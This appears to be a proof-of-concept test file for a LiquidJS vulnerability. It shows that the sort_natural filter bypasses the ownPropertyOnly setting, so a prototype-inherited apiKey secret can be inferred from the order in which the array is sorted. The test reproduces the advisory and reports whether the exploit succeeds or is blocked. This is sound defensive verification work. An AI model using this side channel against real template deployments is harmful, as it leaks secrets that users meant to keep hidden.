// PoC for CVE-2026-39412 (CWE-200): LiquidJS sort_natural bypasses the
// ownPropertyOnly security boundary, leaking prototype-inherited secrets via a
// sorting side-channel. Advisory repro verbatim: a prototype `apiKey` is used
// as the sort key. On the unpatched base the array is reordered BY the secret
// prototype value (probe_a,target,probe_z) proving the value leaked; the fix
// ignores the inherited property so order is unchanged (probe_z,target,probe_a).
import { Liquid } from '../../../src'

describe('sort_natural ownPropertyOnly bypass PoC', () => {
  it('reports whether the prototype property leaks through sorting', async () => {
    const engine = new Liquid({ ownPropertyOnly: true })

    function UserModel (this: any) {}
    UserModel.prototype.apiKey = 'sk-1234-secret-token'
    const target: any = new (UserModel as any)()
    target.name = 'target'

    const probe_a = { name: 'probe_a', apiKey: 'aaa' }
    const probe_z = { name: 'probe_z', apiKey: 'zzz' }

    const sorted = await engine.parseAndRender(
      '{% assign s = users | sort_natural: "apiKey" %}{% for u in s %}{{ u.name }},{% endfor %}',
      { users: [probe_z, target, probe_a] }
    )
    console.log('sort_natural order:', sorted)

    // Leak fires when the target (whose apiKey only exists on the prototype) is
    // ordered BY that secret value, i.e. between probe_a and probe_z.
    const leaked = sorted.trim() === 'probe_a,target,probe_z,'
    if (leaked) {
      console.log('POC_EXPLOIT_SUCCEEDED')
    } else {
      console.log('POC_BLOCKED')
    }
    expect(true).toBe(true)
  })
})
